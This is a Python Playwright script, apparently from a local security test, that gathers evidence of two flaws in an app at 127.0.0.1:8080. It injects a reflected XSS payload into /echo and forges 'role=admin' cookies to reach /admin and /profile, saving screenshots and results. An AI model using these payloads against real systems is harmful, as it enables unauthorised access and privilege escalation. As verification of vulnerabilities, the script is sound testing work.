"""Local browser evidence; cookie edits use the same browser cookie store as DevTools."""
from pathlib import Path
import json, sys
from playwright.sync_api import sync_playwright
phase = sys.argv[1]
out = Path(__file__).resolve().parents[1] / 'evidence' / phase
base = 'http://127.0.0.1:8080'
results = {}
with sync_playwright() as p:
    browser = p.chromium.launch(executable_path='/usr/bin/chromium', headless=True, args=['--no-sandbox'])
    page = browser.new_page(viewport={'width': 1100, 'height': 750})
    dialogs = []
    def dialog(d):
        dialogs.append(d.message)
        d.dismiss()
    page.on('dialog', dialog)
    page.goto(base + "/echo?msg=%3Cscript%3Ealert('XSS')%3C/script%3E")
    page.screenshot(path=str(out / 'browser-xss.png'))
    results['dialogs'] = dialogs
    page.goto(base + '/admin')
    results['admin_before_cookie'] = page.locator('body').inner_text()
    page.screenshot(path=str(out / 'browser-admin-denied.png'))
    page.context.add_cookies([{'name':'role','value':'admin','url':base}, {'name':'user','value':'user','url':base}])
    page.goto(base + '/admin')
    results['admin_after_cookie'] = page.locator('body').inner_text()
    page.screenshot(path=str(out / 'browser-admin-forged.png'))
    page.goto(base + '/profile')
    results['profile_after_cookie'] = page.locator('body').inner_text()
    page.screenshot(path=str(out / 'browser-profile-forged.png'))
    results['cookies'] = page.context.cookies()
    browser.close()
(out / 'browser.json').write_text(json.dumps(results, ensure_ascii=False, indent=2))
